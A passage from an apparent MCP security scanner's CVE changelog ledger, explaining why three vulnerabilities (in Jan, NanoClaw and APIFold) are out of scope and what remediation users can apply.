| CVE-2026-66005 (Jan ≤ 0.8.4 — local API server replaces user-configured trusted hosts with a wildcard reflecting arbitrary origins with credentials → network-adjacent / DNS-rebinding access to the unauthenticated OpenAI-compatible API + MCP tools; MEDIUM 6.3) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-66005) | **Out of scope** — runtime CORS misconfiguration in a desktop app's local server; not a pinned MCP package and not visible in any file a static scanner reads. Fix is a commit (3e1c1e7), no version floor. Upgrade Jan + bind the local API to loopback. (#498) | 2026-07-27 |
| CVE-2026-17433 (NanoClaw ≤ 2.0.64 — improper authorization in `createChatSdkBridge.setup` / "MCP Server Approval"; local; CVSS 3.1 5.3) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-17433) | **Out of scope** — local, source-level authz flaw in NanoClaw's own TypeScript, invisible to a client-config scan, and **no vendor fix exists** (project unresponsive) so there is no floor to pin against. Revisit if a fixed version ships. (#500) | 2026-07-27 |
| CVE-2026-47769 (APIFold before commit 7f19b52 — `/webhooks/:serverSlug/:eventName` accepts unauthenticated JSON with the signature check unconditionally skipped → attacker-controlled data served as trusted MCP resource state; MEDIUM 5.3) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-47769) | **Out of scope** — server-side trust-boundary flaw fixed by a git commit (no PyPI/npm version floor), and the APIFold-generated endpoint is referenced by URL, exposing neither its version nor the missing validators map. Update APIFold past 7f19b52 + require webhook signature validation. (#492) | 2026-07-27 |

## Older CVE ledger

Ledger sections for the **v0.3.58 cut and earlier** (down to v0.3.0) are archived in [docs/changelog/archive/CHANGELOG.cves.md](docs/changelog/archive/CHANGELOG.cves.md).
